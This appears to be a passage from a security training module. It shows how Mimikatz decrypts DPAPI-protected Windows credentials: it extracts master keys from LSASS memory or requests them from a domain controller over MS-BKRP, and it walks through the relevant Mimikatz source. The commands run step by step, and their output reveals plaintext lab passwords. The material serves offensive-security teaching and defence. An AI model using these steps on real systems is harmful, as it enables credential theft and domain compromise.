To start, use `dpapi::cred` and provide the path to a credential file. This extracts the master key identifier (`guidMasterKey`) and the encrypted credential payload (`pbData`). You can also see `dwFlags = 0x20000000` (`system`). When this flag is set, the blob is protected in a way that is intended to be decrypted only by a trusted process such as `lsass.exe` via the DPAPI routine `CryptUnprotectData()`. In practice, this is why we need to recover the corresponding master key and decrypt the credential blob ourselves rather than relying on `CryptUnprotectData()` directly.

`C:\Users\<user>\AppData\Local\Microsoft\Credentials` is the location where Windows stores per-user Credential Manager artifacts as DPAPI-protected credential blobs.

| Folder                                 | What it stores                                                                                                                                                    |
| -------------------------------------- | ----------------------------------------------------------------------------------------------------------------------------------------------------------------- |
| `%LOCALAPPDATA%\Microsoft\Credentials` | Per-user **non-roaming** Credential Manager files, usually DPAPI-protected credential blobs stored locally on the machine.                                        |
| `%APPDATA%\Microsoft\Credentials`      | Per-user **roaming-capable** Credential Manager files, often DPAPI-protected credential blobs that may roam with the user profile (depending on the environment). |
| `%LOCALAPPDATA%\Microsoft\Vault`       | Per-user **Windows Vault (Credential Locker)** data, commonly `*.vcrd` and `*.vpol` files and related metadata, typically DPAPI-protected.                        |


```shell
C:\Users\Administrator>dir /q %APPDATA%\Microsoft\Credentials /s /a
 Volume in drive C has no label.
 Volume Serial Number is 1CE9-1AB3

 Directory of C:\Users\Administrator\AppData\Roaming\Microsoft\Credentials

04/16/2026  06:20 AM    <DIR>          BUILTIN\Administrators .
04/12/2026  12:40 PM    <DIR>          BUILTIN\Administrators ..
04/10/2026  08:09 AM               398 BUILTIN\Administrators A1FA938454A568D9835038209CB8F5EE
04/16/2026  06:20 AM               414 BUILTIN\Administrators E8225BB0B29EBC5FE4FCA4FD53E59BC6
04/16/2026  06:16 AM               406 BUILTIN\Administrators F9A9B72EFDF30FC98108A11DC53EAFC2
               3 File(s)          1,218 bytes

     Total Files Listed:
               3 File(s)          1,218 bytes
               2 Dir(s)  20,477,083,648 bytes free
```

```shell
mimikatz # dpapi::cred /in:C:\Users\Administrator\AppData\Roaming\Microsoft\Credentials\A1FA938454A568D9835038209CB8F5EE
**BLOB**
  dwVersion          : 00000001 - 1
  guidProvider       : {df9d8cd0-1501-11d1-8c7a-00c04fc297eb}
  dwMasterKeyVersion : 00000001 - 1
  guidMasterKey      : {d7ca5619-6d83-421b-bd7b-dffe19beb98e}
  dwFlags            : 20000000 - 536870912 (system ; )
  dwDescriptionLen   : 0000003a - 58
  szDescription      : Enterprise Credential Data

  algCrypt           : 00006603 - 26115 (CALG_3DES)
  dwAlgCryptLen      : 000000c0 - 192
  dwSaltLen          : 00000010 - 16
  pbSalt             : 2acff7c9b46fc9c1d9ab37222f626481
  dwHmacKeyLen       : 00000000 - 0
  pbHmackKey         :
  algHash            : 00008004 - 32772 (CALG_SHA1)
  dwAlgHashLen       : 000000a0 - 160
  dwHmac2KeyLen      : 00000010 - 16
  pbHmack2Key        : 6366ac1680c8ddc6b8e93732e1e0777f
  dwDataLen          : 000000c0 - 192
  pbData             : 1f874afaee0defdfb226a0e8ced5787bbeaabdfdce1a4f3b833a64b336448398cf84509a8a8d35dbc94a865a123fcb1ee34d5adcf9ad6b10b52743be77f12b4dab168b716c83ee9d56d30bdee3a48ed86dea8df8cec9cea91de26db1d4f87c52e6528e8b340605c5eb841b0ef8ed3c9f836ceddf01055db341de023ddc18dee9217bb882e7a610257ac81363ffc6bf33521e77d1fdd18cc8583e11b8d58bc5acd5a388378665524c4f9c8bd73c4f869159b8bd82696bda4b00368ac37769c4cf
  dwSignLen          : 00000014 - 20
  pbSign             : 9d3adef97544f74ddb013d03b32e98f60fb06a60

mimikatz # dpapi::cred /in:C:\Users\Administrator\AppData\Roaming\Microsoft\Credentials\E8225BB0B29EBC5FE4FCA4FD53E59BC6
**BLOB**
  dwVersion          : 00000001 - 1
  guidProvider       : {df9d8cd0-1501-11d1-8c7a-00c04fc297eb}
  dwMasterKeyVersion : 00000001 - 1
  guidMasterKey      : {d7ca5619-6d83-421b-bd7b-dffe19beb98e}
  dwFlags            : 20000000 - 536870912 (system ; )
  dwDescriptionLen   : 0000003a - 58
  szDescription      : Enterprise Credential Data

  algCrypt           : 00006603 - 26115 (CALG_3DES)
  dwAlgCryptLen      : 000000c0 - 192
  dwSaltLen          : 00000010 - 16
  pbSalt             : 45f4f7ec777861017e931d46f267aaeb
  dwHmacKeyLen       : 00000000 - 0
  pbHmackKey         :
  algHash            : 00008004 - 32772 (CALG_SHA1)
  dwAlgHashLen       : 000000a0 - 160
  dwHmac2KeyLen      : 00000010 - 16
  pbHmack2Key        : ab39cf98f9154c861b5174fabd58256a
  dwDataLen          : 000000d0 - 208
  pbData             : b11b077a83e8eaf406bfc4e1d9f17ffdc7fe115481164476a91d179c9bda331cb1e26b34388bfea74eed5ec9424df2d2bf0945d00c3df8a6efde2cbf196385b448049ede0fc24363c9930243c4ccaeb101c05e0f0e6fcc3dab46d5d78727fee76cb8e57135103cc7435d750a0e5dedeb98ecd18ca2111fc6620a6d33ffc27443706967379bda1f1c6fc3bb2f23640db92bfee659bbfebd33a3fc23019503fbce0dda2824122d177c0a8fe61ee5a7d39b89f271dda01493b6c647c30fa488878bfd397df984b287b2ab7a7333647bcf4c
  dwSignLen          : 00000014 - 20
  pbSign             : ea9004b0600bf91eedf927e675558ac81f58be90


mimikatz # dpapi::cred /in:C:\Users\Administrator\AppData\Roaming\Microsoft\Credentials\F9A9B72EFDF30FC98108A11DC53EAFC2
**BLOB**
  dwVersion          : 00000001 - 1
  guidProvider       : {df9d8cd0-1501-11d1-8c7a-00c04fc297eb}
  dwMasterKeyVersion : 00000001 - 1
  guidMasterKey      : {d7ca5619-6d83-421b-bd7b-dffe19beb98e}
  dwFlags            : 20000000 - 536870912 (system ; )
  dwDescriptionLen   : 0000003a - 58
  szDescription      : Enterprise Credential Data

  algCrypt           : 00006603 - 26115 (CALG_3DES)
  dwAlgCryptLen      : 000000c0 - 192
  dwSaltLen          : 00000010 - 16
  pbSalt             : 2e158d0d8ecc16f4790a604c1349fe88
  dwHmacKeyLen       : 00000000 - 0
  pbHmackKey         :
  algHash            : 00008004 - 32772 (CALG_SHA1)
  dwAlgHashLen       : 000000a0 - 160
  dwHmac2KeyLen      : 00000010 - 16
  pbHmack2Key        : 0c9f1465353b1eb9cba55960665175ca
  dwDataLen          : 000000c8 - 200
  pbData             : d1b3ac4cf0f66714ebd41aa3f4debf888e6963bd9dbdf0890b69661e17cb49977ae023f05f05a0e82d0c1001d6ac21702c988aea57fbdcd64f4faa85db61c506b164596f261737b593ed6834eeb52d7d779153877b121409d227aac18ed44c4e74f061e67e49875474ce0e10a3bbb5226a6c53eef2e99f0bb8b858337f2094dfad80a0534467a1c3420cc88b2b086d85cf851eb7b69a17e40e4cea52f722c3e86de03460faf8f4b0deb27d1f4b18c02ae21642f99468b0a301a18c502a915e96612458ab9b3ef23b
  dwSignLen          : 00000014 - 20
  pbSign             : efcf918fb134effe42b530f50ed792c4f67f97ab

```

The encrypted master key is stored under the user profile in `AppData\Roaming\Microsoft\Protect\<UserSID>`.

```shell
C:\Users\Administrator>dir /q C:\Users\Administrator\AppData\Roaming\Microsoft\Protect\S-1-5-21-1635562852-2158749973-1976742013-500 /a /s
 Volume in drive C has no label.
 Volume Serial Number is 1CE9-1AB3

 Directory of C:\Users\Administrator\AppData\Roaming\Microsoft\Protect\S-1-5-21-1635562852-2158749973-1976742013-500

03/30/2026  11:01 AM    <DIR>          BUILTIN\Administrators .
11/22/2023  01:53 PM    <DIR>          BUILTIN\Administrators ..
11/22/2023  01:53 PM               468 BUILTIN\Administrators 8ff14ac4-0afa-48ba-8e83-e9c993366e73
03/30/2026  11:01 AM               900 BUILTIN\Administrators BK-CORP
03/30/2026  11:01 AM               740 BUILTIN\Administrators d7ca5619-6d83-421b-bd7b-dffe19beb98e
03/30/2026  11:01 AM                24 BUILTIN\Administrators Preferred
               4 File(s)          2,132 bytes

     Total Files Listed:
               4 File(s)          2,132 bytes
               2 Dir(s)  20,477,358,080 bytes free

```

In this directory, the file named `d7ca5619-6d83-421b-bd7b-dffe19beb98e` matches the `guidMasterKey` value extracted earlier with `dpapi::cred`.

![](images/module-342-049.png)

There are several ways to recover the decrypted master key. One common approach is to use `sekurlsa::dpapi` to extract DPAPI master keys directly from `lsass.exe` memory. This requires `NT AUTHORITY\SYSTEM` privileges.

```shell
C:\Users\Administrator\Desktop\mimikatz_trunk\x64>whoami
nt authority\system

C:\Users\Administrator\Desktop\mimikatz_trunk\x64>mimikatz.exe

mimikatz # sekurlsa::dpapi

<SNIP>

Authentication Id : 0 ; 41248602 (00000000:0275675a)
Session           : RemoteInteractive from 2
User Name         : Administrator
Domain            : CORP
Logon Server      : DC01
Logon Time        : 4/15/2026 5:23:38 AM
SID               : S-1-5-21-1635562852-2158749973-1976742013-500
         [00000000]
         * GUID      :  {d7ca5619-6d83-421b-bd7b-dffe19beb98e}
         * Time      :  4/16/2026 6:20:11 AM
         * MasterKey :  e3297a7df8ed7274199c4bdc309379540f1b2b562c1511552015fe07e021a8bb127ac140f293cb3ace4f8a296c47f03b1079a58f470741c039bb194d37c431f7
         * sha1(key) :  54c5ff40ddc10fb7c6ed5398efe8c0a9d5076ab7
         [00000001]
         * GUID      :  {8ff14ac4-0afa-48ba-8e83-e9c993366e73}
         * Time      :  4/16/2026 6:11:22 AM
         * MasterKey :  9ee7d3182fe5ab7f0b3c297eb7a76025772aef68c4472f4999ac7c51bd51c500227157f45ed7ecc84d0d84f2f634336688368f22d966177d5cfae3a5926330e3
         * sha1(key) :  95465408336428e428968426b35d2baed5f192f5

<SNIP>
```

Once you have the master key, you can decrypt a credential blob by re-running `dpapi::cred` with the `/masterkey` option.

```shell
mimikatz # dpapi::cred /in:C:\Users\Administrator\AppData\Roaming\Microsoft\Credentials\E8225BB0B29EBC5FE4FCA4FD53E59BC6 /masterkey:e3297a7df8ed7274199c4bdc309379540f1b2b562c1511552015fe07e021a8bb127ac140f293cb3ace4f8a296c47f03b1079a58f470741c039bb194d37c431f7

<SNIP>

  TargetName     : Domain:target=hr-panel.intranet.corp.net
  UnkData        : (null)
  Comment        : (null)
  TargetAlias    : (null)
  UserName       : admin
  CredentialBlob : NotAnEasyPassword987
  Attributes     : 0




mimikatz # dpapi::cred /in:C:\Users\Administrator\AppData\Roaming\Microsoft\Credentials\F9A9B72EFDF30FC98108A11DC53EAFC2 /masterkey:e3297a7df8ed7274199c4bdc309379540f1b2b562c1511552015fe07e021a8bb127ac140f293cb3ace4f8a296c47f03b1079a58f470741c039bb194d37c431f7

<SNIP>

  TargetName     : Domain:target=internal-panel.corp.net
  UnkData        : (null)
  Comment        : (null)
  TargetAlias    : (null)
  UserName       : admin
  CredentialBlob : SuperStrongKey1234   <---
  Attributes     : 0
```

Because the master key is the critical element for DPAPI credential decryption, and most follow-on steps can be performed offline once you have it, the remainder of this analysis focuses on how Mimikatz retrieves DPAPI master keys.

The Mimikatz `sekurlsa::dpapi` module is implemented in [kuhl_m_sekurlsa_dpapi](https://github.com/gentilkiwi/mimikatz/blob/4e945fc52198833407f3f7f2d938bb4aacf6f8f9/mimikatz/modules/sekurlsa/packages/kuhl_m_sekurlsa_dpapi.c#L46). This function calls `kuhl_m_sekurlsa_enum` and passes [kuhl_m_sekurlsa_enum_callback_dpapi](https://github.com/gentilkiwi/mimikatz/blob/4e945fc52198833407f3f7f2d938bb4aacf6f8f9/mimikatz/modules/sekurlsa/packages/kuhl_m_sekurlsa_dpapi.c#L52) as the callback.

```c
NTSTATUS kuhl_m_sekurlsa_dpapi(int argc, wchar_t * argv[])
{
	kuhl_m_sekurlsa_enum(kuhl_m_sekurlsa_enum_callback_dpapi, NULL);
	return STATUS_SUCCESS;
}
```

You may recognize [kuhl_m_sekurlsa_enum](https://github.com/gentilkiwi/mimikatz/blob/4e945fc52198833407f3f7f2d938bb4aacf6f8f9/mimikatz/modules/sekurlsa/kuhl_m_sekurlsa.c#L293) from the previous LSASS analysis. It is responsible for locating logon sessions in `lsass.exe` memory.

```c
NTSTATUS kuhl_m_sekurlsa_enum(PKUHL_M_SEKURLSA_ENUM callback, LPVOID pOptionalData)
{
	KIWI_BASIC_SECURITY_LOGON_SESSION_DATA sessionData;
	ULONG nbListes = 1, i;
	PVOID pStruct;
	KULL_M_MEMORY_ADDRESS securityStruct, data = {&nbListes, &KULL_M_MEMORY_GLOBAL_OWN_HANDLE}, aBuffer = {NULL, &KULL_M_MEMORY_GLOBAL_OWN_HANDLE};
	BOOL retCallback = TRUE;
	const KUHL_M_SEKURLSA_ENUM_HELPER * helper;
	NTSTATUS status = kuhl_m_sekurlsa_acquireLSA();

	if(NT_SUCCESS(status))
	{
		sessionData.cLsass = &cLsass;
		sessionData.lsassLocalHelper = lsassLocalHelper;

		if(cLsass.osContext.BuildNumber < KULL_M_WIN_MIN_BUILD_2K3)
			helper = &lsassEnumHelpers[0];
		else if(cLsass.osContext.BuildNumber < KULL_M_WIN_MIN_BUILD_VISTA)
			helper = &lsassEnumHelpers[1];
		else if(cLsass.osContext.BuildNumber < KULL_M_WIN_MIN_BUILD_7)
			helper = &lsassEnumHelpers[2];
		else if(cLsass.osContext.BuildNumber < KULL_M_WIN_MIN_BUILD_8)
			helper = &lsassEnumHelpers[3];
		else if(cLsass.osContext.BuildNumber < KULL_M_WIN_MIN_BUILD_BLUE)
			helper = &lsassEnumHelpers[5];
		else if (cLsass.osContext.BuildNumber < KULL_M_WIN_BUILD_11_24H2)
			helper = &lsassEnumHelpers[6];
		else
			helper = &lsassEnumHelpers[7];


		if((cLsass.osContext.BuildNumber >= KULL_M_WIN_MIN_BUILD_7) && (cLsass.osContext.BuildNumber < KULL_M_WIN_MIN_BUILD_BLUE) && (kuhl_m_sekurlsa_msv_package.Module.Informations.TimeDateStamp > 0x53480000))
			helper++; // yeah, really, I do that =)

		securityStruct.hMemory = cLsass.hLsassMem;
		if(securityStruct.address = LogonSessionListCount)
			kull_m_memory_copy(&data, &securityStruct, sizeof(ULONG));

// <SNIP>
```

The callback [kuhl_m_sekurlsa_enum_callback_dpapi](https://github.com/gentilkiwi/mimikatz/blob/4e945fc52198833407f3f7f2d938bb4aacf6f8f9/mimikatz/modules/sekurlsa/packages/kuhl_m_sekurlsa_dpapi.c#L52) is responsible for locating DPAPI master keys in LSASS memory.

```c
BOOL CALLBACK kuhl_m_sekurlsa_enum_callback_dpapi(IN PKIWI_BASIC_SECURITY_LOGON_SESSION_DATA pData, IN OPTIONAL LPVOID pOptionalData)
{
	KIWI_MASTERKEY_CACHE_ENTRY mesCredentials;
	KULL_M_MEMORY_ADDRESS aBuffer = {&mesCredentials, &KULL_M_MEMORY_GLOBAL_OWN_HANDLE}, aKey = {NULL, &KULL_M_MEMORY_GLOBAL_OWN_HANDLE}, aLsass = {NULL, pData->cLsass->hLsassMem};
	PKUHL_M_SEKURLSA_PACKAGE pPackage = (pData->cLsass->osContext.BuildNumber >= KULL_M_WIN_MIN_BUILD_8) ? &kuhl_m_sekurlsa_dpapi_svc_package : &kuhl_m_sekurlsa_dpapi_lsa_package;
	BYTE dgst[SHA_DIGEST_LENGTH];
	DWORD monNb = 0;

	if(pData->LogonType != Network)
	{
		kuhl_m_sekurlsa_printinfos_logonData(pData);
		if(pPackage->Module.isInit || kuhl_m_sekurlsa_utils_search_generic(pData->cLsass, &pPackage->Module, MasterKeyCacheReferences, ARRAYSIZE(MasterKeyCacheReferences), (PVOID *) &pMasterKeyCacheList, NULL, NULL, NULL))
		{
			aLsass.address = pMasterKeyCacheList;
			if(kull_m_memory_copy(&aBuffer, &aLsass, sizeof(LIST_ENTRY)))
			{
				aLsass.address = mesCredentials.Flink;
				while(aLsass.address != pMasterKeyCacheList)
				{
					if(kull_m_memory_copy(&aBuffer, &aLsass, sizeof(KIWI_MASTERKEY_CACHE_ENTRY)))
					{
						if(SecEqualLuid(pData->LogonId, &mesCredentials.LogonId))
						{
							kprintf(L"\t [%08x]\n\t * GUID      :\t", monNb++);
							kull_m_string_displayGUID(&mesCredentials.KeyUid);
							kprintf(L"\n\t * Time      :\t"); kull_m_string_displayLocalFileTime(&mesCredentials.insertTime);

							if(aKey.address = LocalAlloc(LPTR, mesCredentials.keySize))
							{
								aLsass.address = (PBYTE) aLsass.address + FIELD_OFFSET(KIWI_MASTERKEY_CACHE_ENTRY, key);
								if(kull_m_memory_copy(&aKey, &aLsass, mesCredentials.keySize))
								{
									(*pData->lsassLocalHelper->pLsaUnprotectMemory)(aKey.address, mesCredentials.keySize);
									kprintf(L"\n\t * MasterKey :\t"); kull_m_string_wprintf_hex(aKey.address, mesCredentials.keySize, 0);
									kuhl_m_dpapi_oe_masterkey_add(&mesCredentials.KeyUid, aKey.address, mesCredentials.keySize);
									if(kull_m_crypto_hash(CALG_SHA1, aKey.address, mesCredentials.keySize, dgst, SHA_DIGEST_LENGTH))
										kprintf(L"\n\t * sha1(key) :\t"); kull_m_string_wprintf_hex(dgst, SHA_DIGEST_LENGTH, 0);

                    // <SNIP>
```

Internally, `kuhl_m_sekurlsa_enum_callback_dpapi` uses `kuhl_m_sekurlsa_utils_search_generic` to locate the `MasterKeyCacheReferences` patterns in LSASS memory. This is the same pattern-scanning approach Mimikatz uses to find structures such as `LogonSessionList`.

```c
#if defined(_M_ARM64)
BYTE PTRN_WI64_1803_MasterKeyCacheList[] = {0x09, 0xfd, 0xdf, 0xc8, 0x80, 0x42, 0x00, 0x91, 0x20, 0x01, 0x3f, 0xd6};
KULL_M_PATCH_GENERIC MasterKeyCacheReferences[] = {
	{KULL_M_WIN_BUILD_10_1803,	{sizeof(PTRN_WI64_1803_MasterKeyCacheList),	PTRN_WI64_1803_MasterKeyCacheList},	{0, NULL}, {16, 8}},
};
#elif defined(_M_X64)
BYTE PTRN_W2K3_MasterKeyCacheList[]	= {0x4d, 0x3b, 0xee, 0x49, 0x8b, 0xfd, 0x0f, 0x85};
BYTE PTRN_WI60_MasterKeyCacheList[]	= {0x49, 0x3b, 0xef, 0x48, 0x8b, 0xfd, 0x0f, 0x84};
BYTE PTRN_WI61_MasterKeyCacheList[]	= {0x33, 0xc0, 0xeb, 0x20, 0x48, 0x8d, 0x05}; // InitializeKeyCache to avoid  version change
BYTE PTRN_WI62_MasterKeyCacheList[]	= {0x4c, 0x89, 0x1f, 0x48, 0x89, 0x47, 0x08, 0x49, 0x39, 0x43, 0x08, 0x0f, 0x85};
BYTE PTRN_WI63_MasterKeyCacheList[]	= {0x08, 0x48, 0x39, 0x48, 0x08, 0x0f, 0x85};
BYTE PTRN_WI64_MasterKeyCacheList[]	= {0x48, 0x89, 0x4e, 0x08, 0x48, 0x39, 0x48, 0x08};
BYTE PTRN_WI64_1607_MasterKeyCacheList[]	= {0x48, 0x89, 0x4f, 0x08, 0x48, 0x89, 0x78, 0x08};
										 
KULL_M_PATCH_GENERIC MasterKeyCacheReferences[] = {
	{KULL_M_WIN_BUILD_2K3,		{sizeof(PTRN_W2K3_MasterKeyCacheList),	PTRN_W2K3_MasterKeyCacheList},	{0, NULL}, {-4}},
	{KULL_M_WIN_BUILD_VISTA,	{sizeof(PTRN_WI60_MasterKeyCacheList),	PTRN_WI60_MasterKeyCacheList},	{0, NULL}, {-4}},
	{KULL_M_WIN_BUILD_7,		{sizeof(PTRN_WI61_MasterKeyCacheList),	PTRN_WI61_MasterKeyCacheList},	{0, NULL}, { 7}},
	{KULL_M_WIN_BUILD_8,		{sizeof(PTRN_WI62_MasterKeyCacheList),	PTRN_WI62_MasterKeyCacheList},	{0, NULL}, {-4}},
	{KULL_M_WIN_BUILD_BLUE,		{sizeof(PTRN_WI63_MasterKeyCacheList),	PTRN_WI63_MasterKeyCacheList},	{0, NULL}, {-10}},
	{KULL_M_WIN_BUILD_10_1507,	{sizeof(PTRN_WI64_MasterKeyCacheList),	PTRN_WI64_MasterKeyCacheList},	{0, NULL}, {-7}},
	{KULL_M_WIN_BUILD_10_1607,	{sizeof(PTRN_WI64_1607_MasterKeyCacheList),	PTRN_WI64_1607_MasterKeyCacheList},	{0, NULL}, {11}},
};
#elif defined(_M_IX86)
BYTE PTRN_WALL_MasterKeyCacheList[]	= {0x33, 0xc0, 0x40, 0xa3};
BYTE PTRN_WI60_MasterKeyCacheList[]	= {0x8b, 0xf0, 0x81, 0xfe, 0xcc, 0x06, 0x00, 0x00, 0x0f, 0x84};
KULL_M_PATCH_GENERIC MasterKeyCacheReferences[] = {
	{KULL_M_WIN_BUILD_XP,		{sizeof(PTRN_WALL_MasterKeyCacheList),	PTRN_WALL_MasterKeyCacheList},	{0, NULL}, {-4}},
	{KULL_M_WIN_MIN_BUILD_8,	{sizeof(PTRN_WI60_MasterKeyCacheList),	PTRN_WI60_MasterKeyCacheList},	{0, NULL}, {-16}},// ?
	{KULL_M_WIN_MIN_BUILD_BLUE,	{sizeof(PTRN_WALL_MasterKeyCacheList),	PTRN_WALL_MasterKeyCacheList},	{0, NULL}, {-4}},
};
#endif

// <SNIP>
```

### Decrypting a master key using Microsoft BackupKey Remote Protocol

The Mimikatz `dpapi::masterkey /rpc` option can request a DPAPI master key from a Domain Controller by making an RPC call over the [Microsoft BackupKey Remote Protocol (MS-BKRP)](https://learn.microsoft.com/en-us/openspecs/windows_protocols/ms-bkrp/90b08be4-5175-4177-b4ce-d920d797e3a8). This is the domain’s built-in DPAPI recovery mechanism.


<div class="card bg-light">
    <div class="card-body">
        <p class="mb-0">Make sure you do not run this as <code>NT AUTHORITY\SYSTEM</code>; otherwise, the Domain Controller will deny the request due to the incorrect security context.</p>
    </div>
</div>

```shell
mimikatz # dpapi::masterkey /in:C:\Users\Administrator\AppData\Roaming\Microsoft\Protect\S-1-5-21-1635562852-2158749973-1976742013-500\d7ca5619-6d83-421b-bd7b-dffe19beb98e /rpc
**MASTERKEYS**
  dwVersion          : 00000002 - 2
  szGuid             : {d7ca5619-6d83-421b-bd7b-dffe19beb98e}
  dwFlags            : 00000000 - 0
  dwMasterKeyLen     : 00000088 - 136
  dwBackupKeyLen     : 00000068 - 104
  dwCredHistLen      : 00000000 - 0
  dwDomainKeyLen     : 00000174 - 372
[masterkey]
  **MASTERKEY**
    dwVersion        : 00000002 - 2
    salt             : f8922b6e7add7a7347ff42045c291d5f
    rounds           : 00004650 - 18000
    algHash          : 00008009 - 32777 (CALG_HMAC)
    algCrypt         : 00006603 - 26115 (CALG_3DES)
    pbKey            : c47142e429b073428d2497545359eb6fbb50be921c7bec49c2bcc374a4ba58eca5508f2d43ca9493366fbd1650cd1b930b30a7a530c7ab10fb96b04721620b3c7cf81c46343ec75cb2bd7f14353e0551a37a108d9258542cb776eb40f69788c815831b2ab291375e

[backupkey]
  **MASTERKEY**
    dwVersion        : 00000002 - 2
    salt             : 5b1fade89aa41db19cf619a5e7c18e98
    rounds           : 00004650 - 18000
    algHash          : 00008009 - 32777 (CALG_HMAC)
    algCrypt         : 00006603 - 26115 (CALG_3DES)
    pbKey            : cb73db164e121b1ee99dac15ac4e37f2783ce89147c8c38bf77067ec3fb0ac9bc2c1590e83d515d5db0becbd1d441151d637012f03ff08f2189efeded499466c8d0ff2277272b7d5

[domainkey]
  **DOMAINKEY**
    dwVersion        : 00000002 - 2
    dwSecretLen      : 00000100 - 256
    dwAccesscheckLen : 00000058 - 88
    guidMasterKey    : {3637dd1b-72fb-4fc0-93d2-0b1770212a51}
    pbSecret         : 4b9e4129fe5173f9eb2405e74f6b5aaad939bd258d01e7f334658405b69e22afed906b55c63dca980345efd93c141b4174e5ddbe436f03a9244d054dec7edf72ec41b6298d6103241ca247160982bfe9e8c5edd44718e637c44295c56f3857006953eb2f826d787c25978978b93fe820329455dc351e97d82341cda1a6b09aae79580c14420a14fd9edcd423a2db12c90a0abbe6aeb775cd11b0d8b1315909ccfd2db7d8ab931224407d79412b1c8fec3b5a0103f81751c10d984678f2d48185fd2dbc8ba36fbdbda639c0319726e15811b4b1aa0013f54dc77e82e261b5f84f1d678d8c6c748fa83b68fb6225a379f02919428a67ac170c623acf3c065d853e
    pbAccesscheck    : 62033b8b1e17b126fd72dfddb2104726f54eb73c084b4e1f6ecaa8c0d5a4ff0b44db595198971df1d3c33182ba82be74e6773fcb71d7d0ccc67e737cb7d944b713ac6a401df25f2505ad14c7bc572863e444793faf81ec02


Auto SID from path seems to be: S-1-5-21-1635562852-2158749973-1976742013-500

[backupkey] without DPAPI_SYSTEM:
  key : 91c17d0b4e05bb518671949d1cb5fdf6004b9b2ef43e49e327c56dbadfecced2  <---
  sha1: 0a0d9adecf128a66c67a805cfb4c6201b6806465

[domainkey] with RPC
[DC] 'corp.local' will be the domain
[DC] 'DC01.corp.local' will be the DC server
  key : e3297a7df8ed7274199c4bdc309379540f1b2b562c1511552015fe07e021a8bb127ac140f293cb3ace4f8a296c47f03b1079a58f470741c039bb194d37c431f7
  sha1: 54c5ff40ddc10fb7c6ed5398efe8c0a9d5076ab7
```

The Mimikatz `dpapi::masterkey` command is implemented in [kuhl_m_dpapi_masterkey](https://github.com/gentilkiwi/mimikatz/blob/4e945fc52198833407f3f7f2d938bb4aacf6f8f9/mimikatz/modules/dpapi/kuhl_m_dpapi.c#L149). If the [rpc](https://github.com/gentilkiwi/mimikatz/blob/4e945fc52198833407f3f7f2d938bb4aacf6f8f9/mimikatz/modules/dpapi/kuhl_m_dpapi.c#L335) argument is specified, `kuhl_m_dpapi_masterkey` first checks whether a domain controller (`dc`) was provided. If not, it resolves the domain via [kull_m_net_getCurrentDomainInfo](https://github.com/gentilkiwi/mimikatz/blob/4e945fc52198833407f3f7f2d938bb4aacf6f8f9/mimikatz/modules/dpapi/kuhl_m_dpapi.c#L342), then selects a writable DC and finally calls [kull_m_dpapi_unprotect_domainkey_with_rpc](https://github.com/gentilkiwi/mimikatz/blob/4e945fc52198833407f3f7f2d938bb4aacf6f8f9/mimikatz/modules/dpapi/kuhl_m_dpapi.c#L356).

```cpp
// <SNIP>

if(kull_m_string_args_byName(argc, argv, L"rpc", NULL, NULL))
  {
    kprintf(L"\n[domainkey] with RPC\n");

    if(!(kull_m_string_args_byName(argc, argv, L"dc", &szDc, NULL)))
    {
      if(!kull_m_string_args_byName(argc, argv, L"domain", &szDomain, NULL))
        if(kull_m_net_getCurrentDomainInfo(&pPolicyDnsDomainInfo))
          szDomain = pPolicyDnsDomainInfo->DnsDomainName.Buffer;
      if(szDomain && wcschr(szDomain, L'.'))
      {
        kprintf(L"[DC] \'%s\' will be the domain\n", szDomain);
        if(kull_m_net_getDC(szDomain, DS_WRITABLE_REQUIRED, &szTmpDc))
          szDc = szTmpDc;
      }
      else PRINT_ERROR(L"Domain not present, or doesn\'t look like a FQDN\n");
    }

    if(szDc)
    {
      kprintf(L"[DC] \'%s\' will be the DC server\n", szDc);
      if(kull_m_dpapi_unprotect_domainkey_with_rpc(masterkeys, buffer, szDc, &output, &cbOutput))
        kuhl_m_dpapi_display_MasterkeyInfosAndFree(statusGuid ? &guid : NULL, output, cbOutput, NULL);
    }
    else PRINT_ERROR(L"Domain Controller not present\n");

    if(szTmpDc)
      LocalFree(szTmpDc);
    if(pPolicyDnsDomainInfo)
      LsaFreeMemory(pPolicyDnsDomainInfo);

// <SNIP>
```

The function [kull_m_dpapi_unprotect_domainkey_with_rpc](https://github.com/gentilkiwi/mimikatz/blob/4e945fc52198833407f3f7f2d938bb4aacf6f8f9/modules/kull_m_dpapi.c#L961) calls [kull_m_rpc_bkrp_Restore](https://github.com/gentilkiwi/mimikatz/blob/4e945fc52198833407f3f7f2d938bb4aacf6f8f9/modules/kull_m_dpapi.c#L968) and passes the raw domain key buffer used for recovery.

```c
BOOL kull_m_dpapi_unprotect_domainkey_with_rpc(PKULL_M_DPAPI_MASTERKEYS masterkeys, PVOID rawMasterkeys, LPCWSTR server, PVOID *output, DWORD *outputLen)
{
	BOOL status = FALSE;
	PBYTE out;
	DWORD dwOut;
	*output = NULL;
	*outputLen = 0;
	if(status = kull_m_rpc_bkrp_Restore(server, (PBYTE) rawMasterkeys + FIELD_OFFSET(KULL_M_DPAPI_MASTERKEYS, MasterKey) + masterkeys->dwMasterKeyLen + masterkeys->dwBackupKeyLen + masterkeys->dwCredHistLen, (DWORD) masterkeys->dwDomainKeyLen, (PVOID *) &out, &dwOut))
	{
		*outputLen = dwOut - sizeof(DWORD);
		if(*output = LocalAlloc(LPTR, *outputLen))
			RtlCopyMemory(*output, out + sizeof(DWORD), dwOut - sizeof(DWORD));
		LocalFree(out);
	}
	return status;
}
```

The function [kull_m_rpc_bkrp_Restore](https://github.com/gentilkiwi/mimikatz/blob/4e945fc52198833407f3f7f2d938bb4aacf6f8f9/modules/rpc/kull_m_rpc_bkrp.c#L51) is a small wrapper around [kull_m_rpc_bkrp_generic](https://github.com/gentilkiwi/mimikatz/blob/4e945fc52198833407f3f7f2d938bb4aacf6f8f9/modules/rpc/kull_m_rpc_bkrp.c#L53). It simply selects `BACKUPKEY_RESTORE_GUID` as the RPC operation identifier.

```c
BOOL kull_m_rpc_bkrp_Restore(LPCWSTR NetworkAddr, PVOID DataIn, DWORD dwDataIn, PVOID *pDataOut, DWORD *pdwDataOut)
{
	return kull_m_rpc_bkrp_generic(NetworkAddr, &BACKUPKEY_RESTORE_GUID, DataIn, dwDataIn, pDataOut, pdwDataOut);
}
```

[kull_m_rpc_bkrp_generic](https://github.com/gentilkiwi/mimikatz/blob/4e945fc52198833407f3f7f2d938bb4aacf6f8f9/modules/rpc/kull_m_rpc_bkrp.c#L22) establishes the RPC connection and issues the BackupKey request over [MS-BKRP](https://learn.microsoft.com/en-us/openspecs/windows_protocols/ms-bkrp/90b08be4-5175-4177-b4ce-d920d797e3a8).

